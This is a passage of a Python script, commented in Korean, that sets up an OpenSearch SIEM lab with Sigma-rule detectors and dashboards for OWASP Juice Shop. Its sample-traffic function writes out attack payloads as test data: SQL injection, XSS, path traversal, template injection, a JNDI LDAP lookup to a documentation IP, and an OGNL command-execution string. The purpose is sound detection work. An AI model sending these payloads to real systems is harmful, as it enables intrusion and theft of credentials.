    # and it puts the alias on the new index itself.
    node.call("PUT", f"/_index_template/{LIVE_TEMPLATE}", {
        "index_patterns": ["practice-juice-shop-*"], "priority": 200,
        "template": {**body, "settings": {**body["settings"],
                                          "plugins.index_state_management.rollover_alias": LIVE_ALIAS}}})
    node.call("PUT", f"/_ingest/pipeline/{WEB_PIPELINE}", {
        "description": "다른 웹 서버의 접속 로그를 탐지 규칙이 읽는 필드로 맞춘다", "processors": web_processors(),
        # 뜻밖의 모양 하나 때문에 거절하지 않는다. 거절하면 수집기가 그 묶음을 끝없이 다시 보낸다.
        "on_failure": [
            {"remove": {"field": ["web_line", "web_time", "original"], "ignore_missing": True}},
            {"set": {"field": "event", "value": {"dataset": WEB_UNPARSED}}},
            {"set": {"field": "event_kind", "value": "other"}},
            {"set": {"field": "@timestamp", "value": "{{{_ingest.timestamp}}}", "override": False}},
        ]})
    node.call("PUT", f"/_index_template/{WEB_TEMPLATE}", {
        "index_patterns": [f"{WEB_ALIAS}-*"], "priority": 200,
        "template": {"settings": {**body["settings"], "default_pipeline": WEB_PIPELINE,
                                  "plugins.index_state_management.rollover_alias": WEB_ALIAS},
                     "mappings": web_mappings()}})
    moved = [write_alias(node, alias) for alias in WATCHED]
    # 템플릿은 새로 만드는 인덱스에만 쓰인다. 지금 쓰는 인덱스에도 둔다. 규칙이 매핑에 없는 필드를 쓰면 탐지기에서
    # 그 규칙이 통째로 빠진다.
    copies = {target: KEYWORD for target in [*NORMALIZED.values(), *UNCOMMENTED.values()]}
    node.call("PUT", "/practice-juice-shop-*/_mapping",
              {"properties": {"user_agent": KEYWORD, "query": KEYWORD, "body_fields": KEYWORD, "response_bytes": {"type": "long"}, **copies}})
    node.call("PUT", f"/{WEB_ALIAS}-*/_mapping",
              {"properties": {"source_ip": web_mappings()["properties"]["source_ip"], **copies}})
    # 지금 쓰는 인덱스에도 새 필드의 형식을 둔다. 이미 다른 형식으로 쌓인 인덱스가 있으면 그 인덱스는
    # 그대로 두고, 다음 롤오버로 생기는 인덱스부터 맞는 형식이 된다.
    status, _ = node.call("PUT", "/practice-juice-shop-*/_mapping",
                          {"properties": {"peer_ip": {"type": "ip"}, "forwarded_for": KEYWORD}}, ok=(200, 400))
    if status == 400:
        print("  ! peer_ip 형식을 지금 인덱스에 두지 못했습니다(이미 다른 형식으로 쌓임). 다음 롤오버부터 적용됩니다.")
    return any(moved)


def write_alias(node, alias):
    """The alias the shipper writes through and the detector watches, with a write index.
    True when the write index had to be made or moved."""
    status, found = node.call("GET", f"/_alias/{alias}", ok=(200, 404))
    members = found if status == 200 else {}
    writing = [name for name, info in members.items() if info["aliases"][alias].get("is_write_index")]
    if writing and LIVE_ROLLOVER.match(writing[0]):
        return False
    # Before rollover the shipper wrote one index per day itself and the alias had no
    # write index. Make today's write index and move the flag to it in one step, so the
    # alias never has two; the earlier indexes stay in the alias for searching.
    path = "/" + urllib.parse.quote(WRITE_INDEXES[alias], safe="")
    status, made = node.call("GET", path, ok=(200, 404))
    name = next(iter(made)) if status == 200 else node.call("PUT", path)[1]["index"]
    actions = [{"add": {"index": name, "alias": alias, "is_write_index": True}}]
    actions += [{"add": {"index": other, "alias": alias, "is_write_index": False}}
                for other in members if other != name]
    node.call("POST", "/_aliases", {"actions": actions})
    return True


SAP = "/_plugins/_security_analytics"
# 규칙이 바뀌면 지금 탐지기를 지우지 않고 꺼서 이 접두어를 붙인 이름으로 남긴다(물러난 탐지기).
# 탐지 결과 API(detectorType)는 꺼진 탐지기의 탐지 결과도 돌려주므로, ARTEX 에서 바꾸기 전 탐지 결과가
# 계속 보인다. 물러난 탐지기는 최근 RETIRED_KEEP 번 바꾼 것만 남긴다(더 오래된 것은 지우고, 그 탐지 결과는
# 더 이상 조회되지 않는다).
RETIRED_PREFIX = f"{DETECTOR}-old-"
RETIRED_KEEP = 3
# 탐지기 하나에 담는 규칙 수. 탐지기는 한 번 돌 때 "이번 로그에 걸린 규칙"을 검색 한 번으로 찾는데, 그 검색에
# 크기를 정하지 않아 기본값인 10개까지만 돌아온다(OpenSearch 2.19 alerting 의
# TransportDocLevelMonitorFanOutAction.runPercolateQueryOnTransformedDocs, 2.19.9 에서 확인). 1분 안에 규칙이
# 11개 넘게 걸리면 나머지 규칙의 탐지 결과가 오류 없이 빠지므로, 규칙이 더 많으면 탐지기를 나눈다.
RULES_PER_DETECTOR = 10


# 탐지기는 별칭마다 따로 둔다. 하나가 두 별칭을 보게 하면, 탐지기를 만든 뒤 처음 도는 때까지(1분) 두 번째 별칭에
# 들어온 로그를 검사하지 않고 지나간다(만들 때 첫 별칭의 읽은 자리만 적어 둔다, 2.19.9 에서 확인). 웹 로그를
# 폴더에 넣고 처음 켜면 그 로그가 모두 여기에 걸린다.
def detector_body(name, rule_ids, enabled=True, indices=(LIVE_ALIAS,)):
    return {
        "name": name, "type": "detector", "detector_type": LOG_TYPE, "enabled": enabled,
        "schedule": {"period": {"interval": 1, "unit": "MINUTES"}},
        "inputs": [{"detector_input": {
            "description": "ARTEX: 감사 프록시의 요청 로그와 다른 웹 서버의 접속 로그",
            "indices": list(indices), "custom_rules": [{"id": i} for i in rule_ids], "pre_packaged_rules": []}}],
        # One alert per rule match; no notification channel is attached in the lab.
        "triggers": [{"name": "practice-any-rule", "severity": "3", "types": [LOG_TYPE],
                      "ids": [], "sev_levels": [], "tags": [], "actions": []}],
    }


def detector_input(hit):
    return hit["_source"]["inputs"][0]["detector_input"]


def detector_rule_ids(hit):
    return [rule["id"] for rule in detector_input(hit)["custom_rules"]]


def detector_name(n, alias=LIVE_ALIAS):
    """지금 탐지기의 이름: artex-<별칭>, artex-<별칭>-2, artex-<별칭>-3, …"""
    return f"artex-{alias}" if n == 0 else f"artex-{alias}-{n + 1}"


def retired_at(hit):
    """물러난 탐지기의 이름에 적힌 시각. 함께 물러난 탐지기끼리 같다."""
    return hit["_source"]["name"][len(RETIRED_PREFIX):][:len("20261224-104323")]


def practice_detectors(node):
    """(지금 탐지기 목록, 물러난 탐지기 목록(오래된 것부터))."""
    _, found = node.call("POST", f"{SAP}/detectors/_search", {"size": 100, "query": {"match_all": {}}})
    hits = found["hits"]["hits"]
    current = "|".join(re.escape(detector_name(0, alias)) for alias in WATCHED)
    active = sorted((hit for hit in hits if re.fullmatch(rf"(?:{current})(-\d+)?", hit["_source"].get("name", ""))),
                    key=lambda hit: (len(hit["_source"]["name"]), hit["_source"]["name"]))
    retired = sorted((hit for hit in hits if hit["_source"].get("name", "").startswith(RETIRED_PREFIX)),
                     key=lambda hit: hit["_source"]["name"])
    return active, retired


def practice_rules(node):
    """{규칙 문서 ID: (제목, 규칙 원문)}. 물러난 탐지기가 쓰는 예전 판도 들어 있다."""
    _, found = node.call("POST", f"{SAP}/rules/_search?pre_packaged=false", {
        "size": 500, "query": {"nested": {"path": "rule", "query": {"term": {"rule.category": LOG_TYPE}}}}})
    return {hit["_id"]: (hit["_source"]["title"], hit["_source"].get("rule", "")) for hit in found["hits"]["hits"]}


def rule_files_by_title():
    rules = {}
    for path in sorted(RULES_DIR.glob("*.yml")):
        if path.name.startswith("."):
            # macOS leaves "._name.yml" metadata files behind when the folder is copied
            # to another kind of disk or unpacked on Linux. They are not rules.
            continue
        text = path.read_text(encoding="utf-8")
        rules[next(line.split(":", 1)[1].strip() for line in text.splitlines() if line.startswith("title:"))] = text
    if not rules:
        sys.exit(f"탐지 규칙 파일이 없습니다: {RULES_DIR}")
    return rules


def siem(node, renew=False, now=None):
    """Security Analytics: custom log type, Sigma rules and their detectors, one set for
    each watched alias with at most RULES_PER_DETECTOR rules a detector (idempotent). `renew` replaces the detectors even when
    their rules are the same: one made while the alias had no write index never kept its
    place in the request log.

    A rule cannot be changed while a detector uses it (the forced update fails in 2.19),
    and deleting a rule a detector uses drops that detector's findings. So a changed
    rule is a new rule document, and the detector that used the old one is retired:
    disabled and renamed, with its rules kept, so its findings stay readable."""
    _, found = node.call("POST", f"{SAP}/logtype/_search", {"size": 1, "query": {"term": {"name": LOG_TYPE}}})
    if not found["hits"]["hits"]:
        node.call("POST", f"{SAP}/logtype", {
            "name": LOG_TYPE, "description": "ARTEX 실습 웹 요청 감사 로그 (감사 프록시)", "source": "Custom"})
    files = rule_files_by_title()
    stored = practice_rules(node)
    active, retired = practice_detectors(node)
    in_use = {rule_id for hit in active for rule_id in detector_rule_ids(hit)}
    # 파일과 같은 규칙 문서가 있으면 그대로 쓴다(지금 탐지기가 쓰는 문서를 먼저 고른다).
    reuse = {}
    for rule_id, (title, text) in sorted(stored.items(), key=lambda item: item[0] not in in_use):
        if title in files and title not in reuse and text.strip() == files[title].strip():
            reuse[title] = rule_id
    if active and not renew and len(reuse) == len(files):
        held = {alias: [detector_rule_ids(hit) for hit in active if detector_input(hit)["indices"] == [alias]] for alias in WATCHED}
        if (all(sorted(rule_id for ids in held[alias] for rule_id in ids) == sorted(reuse.values()) for alias in WATCHED)
                and all(len(detector_rule_ids(hit)) <= RULES_PER_DETECTOR for hit in active)
                and len(active) == sum(map(len, held.values()))):
            return len(files)
    stamp = (now or datetime.now(timezone.utc)).strftime("%Y%m%d-%H%M%S")
    for n, hit in enumerate(active):
        name = RETIRED_PREFIX + stamp + (f"-{n + 1}" if len(active) > 1 else "")
        node.call("PUT", f"{SAP}/detectors/{hit['_id']}", detector_body(
            name, detector_rule_ids(hit), enabled=False, indices=detector_input(hit)["indices"]))
        retired.append({**hit, "_source": {**hit["_source"], "name": name}})
    rule_ids = []
    for title, text in files.items():
        if title in reuse:
            rule_ids.append(reuse[title])
            continue
        _, out = node.call("POST", f"{SAP}/rules?category={LOG_TYPE}", text)
        rule_ids.append(out["_id"])
    for alias in WATCHED:
        for n, start in enumerate(range(0, len(rule_ids), RULES_PER_DETECTOR)):
            node.call("POST", f"{SAP}/detectors", detector_body(
                detector_name(n, alias), rule_ids[start:start + RULES_PER_DETECTOR], indices=(alias,)))
    latest = sorted({retired_at(hit) for hit in retired})[-RETIRED_KEEP:]
    kept = [hit for hit in retired if retired_at(hit) in latest]
    for hit in retired:
        if retired_at(hit) not in latest:
            node.call("DELETE", f"{SAP}/detectors/{hit['_id']}", ok=(200, 404))
    keep = set(rule_ids).union(*(detector_rule_ids(hit) for hit in kept))
    # 어느 탐지기도 쓰지 않는 규칙(예전 판, 파일에서 지운 규칙)은 지운다.
    for rule_id in set(stored) - keep:
        node.call("DELETE", f"{SAP}/rules/{rule_id}?forced=true", ok=(200, 404))
    return len(rule_ids)


# 샘플 트래픽용 공개 출발지 IP 와 위치. 실제 실습 트래픽은 사설 IP(컨테이너 네트워크)라
# 위치가 나오지 않으므로, 지역별 출처 패널은 이 샘플 데이터로 보여 준다. IP 는 문서용
# 예약 대역(RFC 5737)이라 실제 호스트를 가리키지 않는다.
GEO = {
    "US": ("미국", "Ashburn", 39.0438, -77.4874),
    "CN": ("중국", "Beijing", 39.9042, 116.4074),
    "RU": ("러시아", "Moscow", 55.7558, 37.6173),
    "KR": ("대한민국", "Seoul", 37.5665, 126.9780),
    "DE": ("독일", "Frankfurt", 50.1109, 8.6821),
    "BR": ("브라질", "São Paulo", -23.5505, -46.6333),
    "IN": ("인도", "Mumbai", 19.0760, 72.8777),
    "GB": ("영국", "London", 51.5074, -0.1278),
}
BROWSER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36")
SQLMAP_UA = "sqlmap/1.8#stable (https://sqlmap.org)"
SCRIPT_UA = "python-requests/2.32.3"
NUCLEI_UA = "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)"


def sample_events(now):
    """Clearly labelled sample traffic (sample=true) with public source IPs and
    geolocation, so the 지역·출처 panels show where attacks come from. Also exercises
    every detection rule, so the ATT&CK panels have coverage (lab/practice-opensearch/tests
    checks that). Real practice traffic uses internal IPs and is not geolocated."""
    B = BROWSER_UA
    # (minutes, method, path[?query], status, iso, ip, user, session, user_agent)
    # 쿼리 문자열은 감사 프록시가 적는 모양 그대로(디코딩한 값) 쓴다.
    plan = [
        # 정상 방문자 (여러 지역)
        (-170, "GET", "/", 200, "KR", "192.0.2.101", "", "s-kr", B),
        (-169, "GET", "/rest/products/search", 200, "KR", "192.0.2.101", "", "s-kr", B),
        (-150, "GET", "/rest/products/1/reviews", 200, "KR", "192.0.2.101", "", "s-kr", B),
        (-120, "GET", "/", 200, "GB", "198.51.100.150", "", "s-gb", B),
        (-119, "GET", "/rest/products/search", 200, "GB", "198.51.100.150", "", "s-gb", B),
        (-60, "GET", "/", 200, "DE", "203.0.113.77", "", "s-de", B),
        (-58, "GET", "/rest/products/search", 200, "DE", "203.0.113.77", "", "s-de", B),
    ]
    # 러시아: 로그인 무차별 대입(실패 8회) 뒤 성공 (credential_access / t1110)
    plan += [(-140 + i, "POST", "/rest/user/login", 401, "RU", "192.0.2.44", "", "s-ru", B) for i in range(8)]
    plan += [
        (-131, "POST", "/rest/user/login", 200, "RU", "192.0.2.44", "admin@juice-sh.op", "s-ru", B),
        (-130, "GET", "/rest/user/whoami", 200, "RU", "192.0.2.44", "admin@juice-sh.op", "s-ru", B),
        # 뚫은 계정의 토큰으로 스크립트가 2단계 인증 비밀값을 읽고(credential_access/t1552) 진행 상태를 바꿈(impact/t1565)
        (-129, "GET", "/rest/2fa/status", 200, "RU", "192.0.2.44", "admin@juice-sh.op", "s-ru", SCRIPT_UA),
        (-128, "PUT", "/rest/continue-code/apply/SAMPLE", 200, "RU", "192.0.2.44", "admin@juice-sh.op", "s-ru", SCRIPT_UA),
    ]
    # 브라질: 로그인 무차별 대입(실패 6회)
    plan += [(-100 + i, "POST", "/rest/user/login", 401, "BR", "198.51.100.9", "", "s-br", B) for i in range(6)]
    plan += [
        # 중국: sqlmap 스캐너 (reconnaissance/t1595 + discovery + collection)
        (-90, "GET", "/rest/products/search?q='", 500, "CN", "198.51.100.23", "", "s-cn", SQLMAP_UA),
        (-89, "GET", "/ftp", 200, "CN", "198.51.100.23", "", "s-cn", SQLMAP_UA),
        (-88, "GET", "/rest/admin/application-configuration", 200, "CN", "198.51.100.23", "", "s-cn", SQLMAP_UA),
        (-87, "GET", "/api/Users", 200, "CN", "198.51.100.23", "", "s-cn", SQLMAP_UA),
        (-86, "GET", "/metrics", 200, "CN", "198.51.100.23", "", "s-cn", SQLMAP_UA),
        (-85, "GET", "/ftp/package.json.bak", 403, "CN", "198.51.100.23", "", "s-cn", SQLMAP_UA),
        # SQL 인젝션(initial_access/t1190). 규칙의 UNION?SELECT 처럼 공백 자리에 ? 를 쓴 패턴이 걸린다.
        (-84, "GET", "/rest/products/search?q=')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--",
         200, "CN", "198.51.100.23", "", "s-cn", SQLMAP_UA),
        # 미국: 수동 공격자 — /ftp 열람·백업 파일·관리 API (discovery/t1083,t1087 + collection/t1005)
        (-50, "GET", "/ftp", 200, "US", "203.0.113.11", "", "s-us", B),
        (-49, "GET", "/ftp/acquisitions.md", 200, "US", "203.0.113.11", "", "s-us", B),
        (-48, "GET", "/ftp/legal.md", 200, "US", "203.0.113.11", "", "s-us", B),
        (-47, "GET", "/ftp/coupons_2013.md.bak", 403, "US", "203.0.113.11", "", "s-us", B),
        # 반사형 XSS 시도(initial_access/t1190)
        (-46, "GET", '/rest/products/search?q=<iframe src="javascript:alert(`xss`)">', 200, "US", "203.0.113.11", "", "s-us", B),
        # 소스 저장소 폴더 찾기(discovery/t1083)
        (-43, "GET", "/.git/config", 404, "US", "203.0.113.11", "", "s-us", B),
        (-45, "GET", "/api/Users", 200, "US", "203.0.113.11", "", "s-us", B),
        (-44, "GET", "/rest/admin/application-configuration", 200, "US", "203.0.113.11", "", "s-us", B),
        # 인도: Nuclei 스캐너
        (-20, "GET", "/", 200, "IN", "203.0.113.200", "", "s-in", NUCLEI_UA),
        (-18, "GET", "/ftp", 200, "IN", "203.0.113.200", "", "s-in", NUCLEI_UA),
        (-16, "GET", "/rest/admin/application-version", 200, "IN", "203.0.113.200", "", "s-in", NUCLEI_UA),
        (-14, "GET", "/ftp/eastere.gg", 403, "IN", "203.0.113.200", "", "s-in", NUCLEI_UA),
        # 경로 탐색·로컬 파일 포함 시도(discovery/t1083)
        (-12, "GET", "/?file=../../../../etc/passwd", 200, "IN", "203.0.113.200", "", "s-in", NUCLEI_UA),
        # 템플릿·JNDI·자바 코드 주입 시도(initial_access/t1190)
        (-11, "GET", "/?name={{7*7}}", 200, "IN", "203.0.113.200", "", "s-in", NUCLEI_UA),
        (-10, "GET", "/?x=${jndi:ldap://203.0.113.200/a}", 200, "IN", "203.0.113.200", "", "s-in", NUCLEI_UA),
        (-9, "GET", '/${@java.lang.Runtime@getRuntime().exec("id")}/', 404, "IN", "203.0.113.200", "", "s-in", NUCLEI_UA),
    ]
    for minutes, method, target, status, iso, ip, user, session, ua in plan:
        path, _, query = target.partition("?")
        name, city, lat, lon = GEO[iso]
        at = (now + timedelta(minutes=minutes)).isoformat(timespec="milliseconds").replace("+00:00", "Z")
        audit = {
            "id": str(uuid.uuid4()), "timestamp": at, "event_kind": "audit", "method": method, "path": path,
            "status": status, "action": "allowed", "source_ip": ip, "user": user, "session": session,
            "user_agent": ua, "target": TARGET, "sample": True, "control_scope": "practice-sample",
            "event": {"dataset": "practice.sample.audit"},
            "geo": {"country_iso": iso, "country_name": name, "city": city, "location": {"lat": lat, "lon": lon}},
        }
        if query:
            audit["query"] = query
        yield audit
        if path == "/ftp" or path.startswith("/ftp/"):
            yield {**audit, "id": str(uuid.uuid4()), "event_kind": "alert", "audit_event_id": audit["id"],
                   "rule_id": "ftp-access-v1", "severity": "low", "event": {"dataset": "practice.sample.alert"},
                   "message": "샘플: /ftp 경로 규칙과 일치한 요청"}


def reseed(node):
    node.call("DELETE", f"/{SAMPLE_INDEX}", ok=(200, 404))
    lines = []
    for doc in sample_events(datetime.now(timezone.utc)):
        lines.append(json.dumps({"index": {"_index": SAMPLE_INDEX, "_id": doc["id"]}}))
        lines.append(json.dumps(doc, ensure_ascii=False))
    _, out = node.call("POST", "/_bulk?refresh=true", "\n".join(lines) + "\n", ndjson=True)
    if out.get("errors"):
        sys.exit("샘플 로그 적재 실패: " + json.dumps(out)[:400])
    return len(lines) // 2


INDEX_PATTERNS = (
    ("practice-juice-shop", "practice-juice-shop-*"),
    ("practice-sample-web", SAMPLE_INDEX),
    (WEB_ALIAS, f"{WEB_ALIAS}-*"),
)


def dashboard_query(compiled):
    """Security Analytics 가 컴파일한 규칙 쿼리를 대시보드(Lucene)에서 쓸 수 있게 바꾼다.
    SA 는 값 안의 공백을 _ws_ 로 적어 둔다. 그대로 쓰면 "UNION SELECT" 처럼 공백이 든
    패턴은 아무 문서와도 맞지 않으므로, 이스케이프한 공백으로 되돌린다. 실습 규칙은 탐지기에서도
    걸리도록 공백 대신 ? 를 쓰지만(lab/practice-opensearch/tests 가 확인), 공백이 든 규칙을
    직접 올린 경우를 위해 남겨 둔다."""
    return compiled.replace("_ws_", "\\ ")


def current_rules(node):
    """The current detectors' rules as (id, stored rule). Retired detectors keep earlier
    versions; they are left out."""
    active, _ = practice_detectors(node)
    current = {rule_id for hit in active for rule_id in detector_rule_ids(hit)} if active else None
    _, found = node.call("POST", f"{SAP}/rules/_search?pre_packaged=false", {
        "size": 500, "query": {"nested": {"path": "rule", "query": {"term": {"rule.category": LOG_TYPE}}}}})
    return [(hit["_id"], hit["_source"]) for hit in found["hits"]["hits"] if current is None or hit["_id"] in current]


def write_rules_file(path, rules):
    """앱이 저장된 로그를 지금 규칙으로 다시 검사할 때 읽을 규칙 (server/siem_overview.go). 조회 전용 계정은
    규칙 정의를 읽을 권한이 없으므로, 권한을 늘리는 대신 여기서 파일로 넘긴다. 비밀값은 없다. 앱 컨테이너가
    다른 사용자로 돌 수 있어 누구나 읽을 수 있게 두고, 바깥의 data(700)가 이 기기의 다른 사용자를 막는다."""
    out = [{"id": rule_id, "title": source["title"], "level": source.get("level", ""),
            "tags": [tag["value"] for tag in source.get("tags") or []],
            "query": (source.get("queries") or [{"value": ""}])[0]["value"],
            "aggregation": bool(source.get("aggregationQueries")),
            "description": source.get("description") or "",
            "false_positives": [fp["value"] for fp in source.get("false_positives") or []]} for rule_id, source in rules]
    path.parent.mkdir(mode=0o755, parents=True, exist_ok=True)
    path.parent.chmod(0o755)
    # 앱이 반쯤 쓴 파일을 읽지 않게 새 파일로 바꿔 넣는다.
    draft = path.with_name(path.name + ".tmp")
    draft.write_text(json.dumps({"rules": sorted(out, key=lambda r: r["title"])}, ensure_ascii=False, indent=2) + "\n")
    draft.chmod(0o644)
    draft.replace(path)


def detection_queries(node):
    """Each document rule of the current detectors as (short title, level, Lucene query),
    as the detector compiled it."""
    rules = []
    for _, source in current_rules(node):
        # An aggregation rule counts documents its selection matches; alone, the
        # selection is not the rule, so it is left to the detector's own findings.
        if source.get("aggregationQueries") or not source.get("queries"):
            continue
        rules.append((source["title"].replace("ARTEX practice - ", ""), source.get("level", ""),
                      dashboard_query(source["queries"][0]["value"])))
    order = ["critical", "high", "medium", "low", "informational"]
    return sorted(rules, key=lambda r: (order.index(r[1]) if r[1] in order else len(order), r[0]))


# MITRE ATT&CK 전술 → 한국어 표시. 규칙 파일의 attack.<전술> 태그를 사람이 읽을 이름으로 바꾼다.
ATTACK_TACTICS = {
    "reconnaissance": "정찰", "resource_development": "자원 개발", "initial_access": "초기 침투",
    "execution": "실행", "persistence": "지속성", "privilege_escalation": "권한 상승",
    "defense_evasion": "방어 회피", "credential_access": "자격 증명 접근", "discovery": "탐색",
    "lateral_movement": "내부 이동", "collection": "수집", "command_and_control": "명령·제어",
    "exfiltration": "유출", "impact": "영향",
}
ATTACK_ORDER = list(ATTACK_TACTICS)


def rule_attack_tags():
    """규칙 파일에서 ATT&CK 태그를 읽어 {간략 제목: (전술, 기법)} 로 돌려준다.
    detection_queries() 가 돌려주는 제목(접두어 제거)과 같은 키를 쓴다. yaml 의존성 없이 줄 단위로 읽는다."""
    tags = {}
    for path in sorted(RULES_DIR.glob("*.yml")):
        if path.name.startswith("."):
            continue
        title, tactic, technique, in_tags = None, None, None, False
        for line in path.read_text(encoding="utf-8").splitlines():
            if line.startswith("title:"):
                title = line.split(":", 1)[1].strip().replace("ARTEX practice - ", "")
            elif line.rstrip() == "tags:":
                in_tags = True
            elif in_tags:
                item = line.strip()
                if item.startswith("- attack."):
                    value = item[len("- attack."):].strip()
                    if len(value) > 1 and value[0] == "t" and value[1].isdigit():
                        technique = value.upper()
                    else:
                        tactic = value
                elif not item.startswith("-"):
                    in_tags = False
        if title and tactic:
            tags[title] = (tactic, technique or "")
    return tags


SIEM_DASHBOARD = "artex-siem-overview"
FINDINGS_INDEX = f".opensearch-sap-{LOG_TYPE}-findings*"
# Objects earlier versions of the dashboard created and this one no longer uses.
SIEM_RETIRED = [("visualization", f"artex-siem-{name}") for name in ("guide", "totals", "sources", "paths", "agents", "logins")]
LEVELS = ["critical", "high", "medium", "low", "informational"]
LEVEL_COLORS = {"critical": "#BD271E", "high": "#E7664C", "medium": "#DA8B45", "low": "#6092C0", "informational": "#98A2B3"}
STATUS_COLORS = {"2xx": "#54B399", "3xx": "#6092C0", "4xx": "#D6BF57", "5xx": "#E7664C", "응답 없음": "#98A2B3"}
SA = "/app/opensearch_security_analytics_dashboards#"
SIEM_HEADER = f"""## ARTEX 실습 SIEM 개요
감사 프록시가 기록한 Juice Shop 요청 로그(`practice-juice-shop-*`)와 Security Analytics 탐지기 `{DETECTOR}`(규칙이 10개를 넘으면 `{DETECTOR}-2`부터 나눠 담음)의 탐지 결과를 한 화면에 모았습니다. 오른쪽 위에서 기간을 바꾸면 모든 패널에 적용됩니다.

**바로 가기** · [탐지 결과]({SA}/findings) · [경보]({SA}/alerts) · [탐지기]({SA}/detectors) · [탐지 규칙]({SA}/rules) · [로그 검색 (Discover)](/app/data-explorer/discover)
"""


def siem_objects(pattern, sample_pattern, rules, attack):
    """Saved objects for the SIEM overview: visualizations, saved searches, one dashboard."""
    audit = "event_kind:audit"
    suspicious = " OR ".join(f"({query})" for _, _, query in rules) or "event_kind:alert"
    rule_filters = [{"input": {"query": query, "language": "lucene"}, "label": f"[{level}] {title}"} for title, level, query in rules]
    # Rules of one level share a hue; a second rule of the level takes the lighter shade.
    shades = {"critical": ["#BD271E", "#E7664C"], "high": ["#E7664C", "#F2A58E"], "medium": ["#DA8B45", "#D6BF57"],
              "low": ["#6092C0", "#54B399", "#9170B8"], "informational": ["#98A2B3", "#D3DAE6"]}
    rule_colors, used = {}, {}
    for title, level, _ in rules:
        palette = shades.get(level, ["#98A2B3"])
        rule_colors[f"[{level}] {title}"] = palette[used.get(level, 0) % len(palette)]
        used[level] = used.get(level, 0) + 1
    index_ref = [{"name": "kibanaSavedObjectMeta.searchSourceJSON.index", "type": "index-pattern", "id": pattern}]
    sample_ref = [{"name": "kibanaSavedObjectMeta.searchSourceJSON.index", "type": "index-pattern", "id": sample_pattern}]
    no_index = json.dumps({"query": {"query": "", "language": "kuery"}, "filter": []})

    def vis(name, title, kind, params, aggs, query=audit, language="kuery", colors=None, ref=None):
        indexed = kind not in ("markdown", "vega")
        meta = json.dumps({"query": {"query": query, "language": language}, "filter": [],
                           "indexRefName": "kibanaSavedObjectMeta.searchSourceJSON.index"}) if indexed else no_index
        return {"type": "visualization", "id": f"artex-siem-{name}", "references": (ref or index_ref) if indexed else [], "attributes": {
            "title": title, "description": "", "version": 1,
            "uiStateJSON": json.dumps({"vis": {"colors": colors}} if colors else {}, ensure_ascii=False),
            "visState": json.dumps({"title": title, "type": kind, "params": params, "aggs": aggs}, ensure_ascii=False),
            "kibanaSavedObjectMeta": {"searchSourceJSON": meta}}}

    def text(name, markdown):
        return vis(name, markdown.splitlines()[0].lstrip("# "), "markdown", {"fontSize": 12, "openLinksInNewTab": False, "markdown": markdown}, [])

    def section(name, title, caption):
        return text(f"section-{name}", f"### {title}\n{caption}")

    def count(label="요청 수"):
        return {"id": "1", "enabled": True, "type": "count", "schema": "metric", "params": {"customLabel": label}}

    def metric_agg(agg_id, kind, field, label):
        return {"id": agg_id, "enabled": True, "type": kind, "schema": "metric", "params": {"field": field, "customLabel": label}}

    def terms(field, label, size=10, schema="bucket", agg_id="2"):
        return {"id": agg_id, "enabled": True, "type": "terms", "schema": schema, "params": {
            "field": field, "orderBy": "1", "order": "desc", "size": size, "otherBucket": False, "missingBucket": False, "customLabel": label}}

    def over_time():
        return {"id": "2", "enabled": True, "type": "date_histogram", "schema": "segment", "params": {
            "field": "@timestamp", "useNormalizedOpenSearchInterval": True, "scaleMetricValues": False, "interval": "auto",
            "drop_partials": False, "min_doc_count": 1, "extended_bounds": {}, "customLabel": "시각"}}

    def filters(items, schema="group", agg_id="3"):
        return {"id": agg_id, "enabled": True, "type": "filters", "schema": schema, "params": {"filters": items}}

    def kql(query, label):
        return {"input": {"query": query, "language": "kuery"}, "label": label}

    def chart(kind="histogram", series="histogram", horizontal=False, stacked=True, legend=True, value_title="요청 수"):
        category = {"id": "CategoryAxis-1", "type": "category", "position": "left" if horizontal else "bottom", "show": True, "style": {},
                    "scale": {"type": "linear"}, "labels": {"show": True, "filter": not horizontal, "truncate": 200}, "title": {}}
        value = {"id": "ValueAxis-1", "name": "LeftAxis-1", "type": "value", "position": "bottom" if horizontal else "left", "show": True,
                 "style": {}, "scale": {"type": "linear", "mode": "normal"},
                 "labels": {"show": True, "rotate": 0, "filter": False, "truncate": 100}, "title": {"text": value_title}}
        return {"type": kind, "grid": {"categoryLines": False, "valueAxis": "ValueAxis-1"}, "categoryAxes": [category], "valueAxes": [value],
                "seriesParams": [{"show": True, "type": series, "mode": "stacked" if stacked else "normal",
                                  "data": {"label": value_title, "id": "1"}, "valueAxis": "ValueAxis-1", "interpolate": "linear",
                                  "drawLinesBetweenPoints": True, "lineWidth": 2, "showCircles": False}],
                "addTooltip": True, "addLegend": legend, "legendPosition": "bottom" if not horizontal else "right", "times": [],
                "addTimeMarker": False, "labels": {"show": False},
                "thresholdLine": {"show": False, "value": 10, "width": 1, "style": "full", "color": "#E7664C"}}

    def tile(name, label, agg, query, ranges=None, ref=None):
        # A coloured number: green at zero, then amber and red as the count grows.
        style = {"bgFill": "#000", "bgColor": False, "labelColor": bool(ranges), "subText": "", "fontSize": 44}
        params = {"addTooltip": True, "addLegend": False, "type": "metric", "metric": {
            "percentageMode": False, "useRanges": bool(ranges), "colorSchema": "Green to Red",
            "metricColorMode": "Labels" if ranges else "None",
            "colorsRange": [{"from": a, "to": b} for a, b in (ranges or [(0, 100000000)])],
            "labels": {"show": True}, "invertColors": False, "style": style}}
        agg = {**agg, "params": {**agg["params"], "customLabel": label}}
        return vis(f"kpi-{name}", label, "metric", params, [agg], query=query[0], language=query[1], ref=ref)

    def findings(name, title, layers):
        # The detector's own findings, read from its findings index (finding time is epoch ms).
        spec = {
            "$schema": "https://vega.github.io/schema/vega-lite/v5.json",
            "data": {"url": {"index": FINDINGS_INDEX, "body": {
                "size": 5000, "sort": [{"timestamp": "desc"}], "_source": ["timestamp", "queries.name", "queries.tags"],
                "query": {"bool": {"filter": [
                    {"range": {"timestamp": {"gte": {"%timefilter%": "min"}, "lte": {"%timefilter%": "max"}}}},
                    {"nested": {"path": "queries", "query": {"exists": {"field": "queries.name"}}}}]}}}},
                "format": {"property": "hits.hits"}},
            "transform": [
                {"calculate": "datum._source.queries", "as": "matched"},
                {"flatten": ["matched"], "as": ["rule_match"]},
                {"calculate": "replace(datum.rule_match.name, 'ARTEX practice - ', '')", "as": "rule"},
